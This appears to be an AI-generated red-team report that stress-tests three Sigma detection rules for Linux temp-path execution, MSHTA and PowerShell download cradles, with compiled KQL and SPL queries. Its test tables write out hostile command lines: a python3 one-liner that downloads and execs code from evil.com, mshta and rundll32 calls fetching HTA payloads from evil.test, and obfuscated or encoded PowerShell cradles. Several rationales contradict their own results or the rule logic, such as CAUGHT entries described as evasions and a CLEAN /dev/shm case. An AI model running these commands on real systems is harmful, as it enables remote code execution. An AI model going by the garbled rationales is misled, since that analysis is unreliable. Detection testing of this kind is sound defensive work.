# AI Red-Team & False-Positive Stress-Test Report

*Generated: **2026-12-21 13:21 UTC** | Model: `gemini-3.5-flash-lite` | Every AI-generated synthetic log below is executed live against the Sigma rule evaluator.*

---
## Suspicious Linux Binary Execution from Temporary or Shared Memory Paths (`linux_tmp_or_shm_execution.yml`)
- **Platform:** `linux` | **Severity:** `MEDIUM` | **MITRE:** `T1036.005`, `T1059.004`
- **Deterministic Unit Tests:** **4/4 passed**

**Compiled Microsoft Defender XDR / Sentinel KQL:**
```kql
DeviceProcessEvents
| where (FolderPath startswith "/tmp/" or FolderPath startswith "/dev/shm/" or FolderPath startswith "/var/tmp/") and (not(((InitiatingProcessFolderPath endswith "/apt" or InitiatingProcessFolderPath endswith "/apt-get" or InitiatingProcessFolderPath endswith "/dpkg" or InitiatingProcessFolderPath endswith "/yum" or InitiatingProcessFolderPath endswith "/dnf" or InitiatingProcessFolderPath endswith "/pip" or InitiatingProcessFolderPath endswith "/pip3") or (FolderPath contains "/tmp/go-build" or FolderPath contains "/tmp/pip-build" or FolderPath contains "/tmp/pytest-"))))
```
**Compiled Splunk SPL:**
```spl
Image IN ("/tmp/*", "/dev/shm/*", "/var/tmp/*") NOT (ParentImage IN ("*/apt", "*/apt-get", "*/dpkg", "*/yum", "*/dnf", "*/pip", "*/pip3") OR Image IN ("*/tmp/go-build*", "*/tmp/pip-build*", "*/tmp/pytest-*"))
```
### AI Stress-Test Scorecard: **55/100**
> **Blind-Spot Summary:** The rule heavily relies on hardcoded absolute path prefixes for both execution targets and parent process filters, missing fileless execution, alternative writable locations, and indirect execution via interpreters.

#### 1. Adversarial Evasion Tests (Live Execution)
| Scenario | CommandLine / Image | Evaluator Result | Rationale |
| :--- | :--- | :--- | :--- |
| Execution via current working directory indirection bypassing absolute path detection | `Image: /bin/sh ; Cmd: cd /tmp && ./malicious_payload` | **BYPASSED (FN Risk)** | The rule checks for Image startswith /tmp/, but when invoking a binary directly from the current working directory while in /tmp, the Image path populated by the kernel might reflect a relative execution or direct binary name without absolute directory structure depending on the logging agent. |
| Staging the binary in an unmonitored world-writable subdirectory not covered by the sigma rule | `Image: /var/run/payload ; Cmd: /var/run/payload --connect` | **BYPASSED (FN Risk)** | The rule explicitly targets /tmp/, /dev/shm/, and /var/tmp/, completely ignoring other common world-writable locations such as /var/run, /dev/mqueue, or /run/lock. |
| Interpreter wrapper execution executing code entirely from memory or non-matching path | `Image: /usr/bin/python3 ; Cmd: python3 -c import urllib.request; exec(urllib.request.urlopen('http://evil.com/payload').read())` | **BYPASSED (FN Risk)** | Executes malicious logic via interpreter memory without dropping an executable file directly into the monitored staging paths, rendering path-based detection ineffective. |

#### 2. Noisy Enterprise Benign Tests (Live Execution)
| Scenario | CommandLine / Image | Evaluator Result | Rationale |
| :--- | :--- | :--- | :--- |
| Ansible automated configuration management pushing and running scripts from temporary paths | `Image: /tmp/.ansible/tmp/ansible-tmp-1710000000.0-123456789/AnsiballZ_setup.py ; Cmd: /usr/bin/python3 /tmp/.ansible/tmp/.../AnsiballZ_setup` | **FALSE POSITIVE HIT** | Configuration management tools frequently drop and execute python or shell scripts out of hidden subdirectories in /tmp, causing frequent false positives. |
| Docker container runtime or buildah unpacking and executing temporary build steps | `Image: /var/tmp/buildah123456/root/bin/setup ; Cmd: /var/tmp/buildah123456/root/bin/setup --init` | **FALSE POSITIVE HIT** | Container management utilities often utilize /var/tmp for mounting layers and executing helper binaries during container image builds. |
| Vendor deployment software executing an installation script out of /dev/shm | `Image: /dev/shm/install_helper ; Cmd: /dev/shm/install_helper --silent` | CLEAN (No Alert) | Although dpkg parent path is filtered, some third-party installers invoke helper scripts spawned via wrapper scripts rather than directly as the parent image of dpkg, bypassing the filter. |

#### 3. Concrete Tuning & Hardening Recommendations
- Expand the scope of monitored directories to include other common staging locations like /var/run, /run/user, and /dev/mqueue.
- Add additional legitimate parent process filters such as common configuration management tools (ansible, puppet, chef) and container engines.
- Incorporate command-line inspection for known interpreter flags or suspicious staging paths passed as arguments rather than solely relying on the executable path.

---
## Suspicious MSHTA Remote Payload or Scriptlet Execution (`win_mshta_suspicious_execution.yml`)
- **Platform:** `windows` | **Severity:** `HIGH` | **MITRE:** `T1218.005`
- **Deterministic Unit Tests:** **4/4 passed**

**Compiled Microsoft Defender XDR / Sentinel KQL:**
```kql
DeviceProcessEvents
| where FolderPath endswith "\\mshta.exe" and (ProcessCommandLine contains "http://" or ProcessCommandLine contains "https://" or ProcessCommandLine contains "javascript:" or ProcessCommandLine contains "vbscript:" or ProcessCommandLine contains "javascr%" or ProcessCommandLine contains "vbscr%" or ProcessCommandLine contains "GetObject(" or ProcessCommandLine contains "script:" or ProcessCommandLine contains ".hta" or ProcessCommandLine contains "\\") and (not(((ProcessCommandLine contains "C:\\Program Files\\" or ProcessCommandLine contains "C:\\Program Files (x86)\\") and (InitiatingProcessFolderPath endswith "\\msiexec.exe" or InitiatingProcessFolderPath endswith "\\TrustedInstaller.exe"))))
```
**Compiled Splunk SPL:**
```spl
Image="*\\mshta.exe" CommandLine IN ("*http://*", "*https://*", "*javascript:*", "*vbscript:*", "*javascr%*", "*vbscr%*", "*GetObject(*", "*script:*", "*.hta*", "*\\*") NOT (CommandLine IN ("*C:\\Program Files\\*", "*C:\\Program Files (x86)\\*") ParentImage IN ("*\\msiexec.exe", "*\\TrustedInstaller.exe"))
```
### AI Stress-Test Scorecard: **55/100**
> **Blind-Spot Summary:** The rule is overly reliant on exact string matches for protocol prefixes and backslashes, making it vulnerable to obfuscation via environment variables, alternate slash formatting, and proxy utilities like rundll32.

#### 1. Adversarial Evasion Tests (Live Execution)
| Scenario | CommandLine / Image | Evaluator Result | Rationale |
| :--- | :--- | :--- | :--- |
| Bypassing the backslash filter by utilizing forward slashes for UNC-style paths and web payloads, which mshta accepts. | `Image: C:\Windows\System32\mshta.exe ; Cmd: mshta.exe http:/evil.test/payload.hta` | CAUGHT | The rule checks for '\' or explicit 'http://'/'https://', but simple path normalization can allow single forward slashes combined with alternate URL schemes or IP formats like http://127.0.0.1/. |
| Using environment variable expansion and string concatenation inside the command line to break exact keyword matches. | `Image: C:\Windows\System32\mshta.exe ; Cmd: mshta.exe %COMSPEC:c=h%tt%COMSPEC:c=p%://evil.test/payload.hta` | CAUGHT | Environment variable substitution avoids direct string signatures for 'http://' while still executing successfully via cmd/mshta. |
| Invoking mshta via rundll32 or a renamed binary to bypass the strict image endswith check. | `Image: C:\Windows\System32\rundll32.exe ; Cmd: rundll32.exe url.dll,FileProtocolHandler https://evil.test/payload.hta` | **BYPASSED (FN Risk)** | Rundll32 handles protocol handlers natively, avoiding direct invocation of mshta.exe while executing the same underlying remote HTA capability. |

#### 2. Noisy Enterprise Benign Tests (Live Execution)
| Scenario | CommandLine / Image | Evaluator Result | Rationale |
| :--- | :--- | :--- | :--- |
| Legitimate enterprise deployment tool invoking mshta with an intranet path containing backslashes. | `Image: C:\Windows\System32\mshta.exe ; Cmd: mshta.exe \\intranet.corp.local\shares\deploy\tool.hta` | **FALSE POSITIVE HIT** | Corporate environments frequently use UNC paths to deploy administrative HTA applications, triggering the '\' and '.hta' detection criteria. |
| Local application setup placing a helper script outside Program Files during custom software installation. | `Image: C:\Windows\System32\mshta.exe ; Cmd: mshta.exe C:\Tools\CustomApp\config.hta` | **FALSE POSITIVE HIT** | Custom enterprise applications installed to custom directories like C:\Tools trigger the rule because they use msiexec but fall outside the Program Files exception list. |
| Internal developer testing an intranet web application using an IP address and HTTP protocol. | `Image: C:\Windows\System32\mshta.exe ; Cmd: mshta.exe http://10.10.50.20/app/launcher.hta` | **FALSE POSITIVE HIT** | Developers frequently test local intranet web applications over HTTP, which matches the 'http://' and '.hta' rule conditions. |

#### 3. Concrete Tuning & Hardening Recommendations
- Refine the path condition to account for standard internal corporate software deployment directories rather than strictly excluding C:\Program Files\.
- Add parent process contextual filtering to reduce noise from legitimate management utilities (e.g., SCCM, enterprise deployment frameworks).
- Normalize command-line arguments in the KQL query to strip whitespace and expansion artifacts before matching string patterns.

---
## Suspicious PowerShell Encoded or Download Cradle Execution (`win_powershell_encoded_download_cradle.yml`)
- **Platform:** `windows` | **Severity:** `HIGH` | **MITRE:** `T1059.001`, `T1105`
- **Deterministic Unit Tests:** **4/4 passed**

**Compiled Microsoft Defender XDR / Sentinel KQL:**
```kql
DeviceProcessEvents
| where (FolderPath endswith "\\powershell.exe" or FolderPath endswith "\\pwsh.exe") and (ProcessCommandLine contains "Invoke-Expression" or ProcessCommandLine contains "IEX " or ProcessCommandLine contains "DownloadString" or ProcessCommandLine contains "DownloadFile" or ProcessCommandLine contains "Invoke-WebRequest" or ProcessCommandLine contains "Invoke-RestMethod" or ProcessCommandLine contains " iwr " or ProcessCommandLine contains " irm " or ProcessCommandLine contains "HttpClient" or ProcessCommandLine contains "[scriptblock]::Create" or ProcessCommandLine contains "FromBase64String" or ProcessCommandLine contains "-EncodedCommand" or ProcessCommandLine contains " -enc " or ProcessCommandLine contains " -enco " or ProcessCommandLine contains " -en " or ProcessCommandLine contains " -ec " or ProcessCommandLine contains " -e ") and (not((InitiatingProcessFolderPath endswith "\\IntuneManagementExtension.exe" or InitiatingProcessFolderPath endswith "\\CcmExec.exe" or InitiatingProcessFolderPath endswith "\\BESClient.exe" or InitiatingProcessFolderPath endswith "\\TaniumClient.exe")))
```
**Compiled Splunk SPL:**
```spl
Image IN ("*\\powershell.exe", "*\\pwsh.exe") CommandLine IN ("*Invoke-Expression*", "*IEX *", "*DownloadString*", "*DownloadFile*", "*Invoke-WebRequest*", "*Invoke-RestMethod*", "* iwr *", "* irm *", "*HttpClient*", "*[scriptblock]::Create*", "*FromBase64String*", "*-EncodedCommand*", "* -enc *", "* -enco *", "* -en *", "* -ec *", "* -e *") NOT (ParentImage IN ("*\\IntuneManagementExtension.exe", "*\\CcmExec.exe", "*\\BESClient.exe", "*\\TaniumClient.exe"))
```
### AI Stress-Test Scorecard: **62/100**
> **Blind-Spot Summary:** The rule is highly susceptible to string-splitting, custom variable assignment for method names, and alternate PowerShell invocation wrappers. Attackers can bypass substring filters entirely by assembling download cradles dynamically at runtime.

#### 1. Adversarial Evasion Tests (Live Execution)
| Scenario | CommandLine / Image | Evaluator Result | Rationale |
| :--- | :--- | :--- | :--- |
| Variable concatenation and case scrambling of download cradle | `Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe ; Cmd: powershell.exe -noni -c "$d=('Down'+'load'+'String'); (New-Object Ne` | **BYPASSED (FN Risk)** | Splits string literal tokens to evade static substring matching for 'DownloadString'. |
| Alternative unicode/hex escaping and custom base64 invocation wrapper | `Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe ; Cmd: powershell.exe set-alias iex New-Object; iex Net.WebClient` | CAUGHT | Uses alias redefinition and indirect invocation to hide explicit IEX and download method patterns. |
| Abbreviated flag concatenation without spaces (-encodedcommand alternative syntax) | `Image: C:\Program Files\PowerShell\7\pwsh.exe ; Cmd: pwsh.exe /e:SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB` | **BYPASSED (FN Risk)** | Utilizes forward slash flag delimiter and alternative flag format '/e:' instead of hyphen prefix spaces. |

#### 2. Noisy Enterprise Benign Tests (Live Execution)
| Scenario | CommandLine / Image | Evaluator Result | Rationale |
| :--- | :--- | :--- | :--- |
| CI/CD pipeline runner downloading internal package setup script | `Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe ; Cmd: powershell.exe -ExecutionPolicy Bypass -NoProfile -Command "Invoke-W` | **FALSE POSITIVE HIT** | Legitimate enterprise DevOps automation routinely uses Invoke-WebRequest to fetch and deploy deployment scripts. |
| Admin troubleshooting remote connectivity via WebRequest | `Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe ; Cmd: powershell.exe -Command "Invoke-RestMethod -Uri 'https://api.ipify.o` | **FALSE POSITIVE HIT** | Standard network health diagnostics and API queries invoke Invoke-RestMethod for connectivity checks. |
| Software deployment script decoding installation configuration payload | `Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe ; Cmd: powershell.exe -EncodedCommand QQBjAHQAaQB2AGUARABpAHIAZWN0AG8AcgB5A` | **FALSE POSITIVE HIT** | Enterprise installers packaged via MSI or custom wrappers often execute Base64-encoded strings during setup. |

#### 3. Concrete Tuning & Hardening Recommendations
- Incorporate AMSI telemetry or Script Block Logging (Event ID 4104) to catch obfuscated payloads after runtime deobfuscation rather than relying solely on process command-line strings.
- Add allowlist filters for common CI/CD runner parent paths (e.g., gitlab-runner.exe, jenkins.exe) and deployment mechanisms to reduce false positives.
- Normalize command-line strings in KQL logic (e.g., stripping whitespace, converting to lowercase) to eliminate simple spacing evasion tricks.
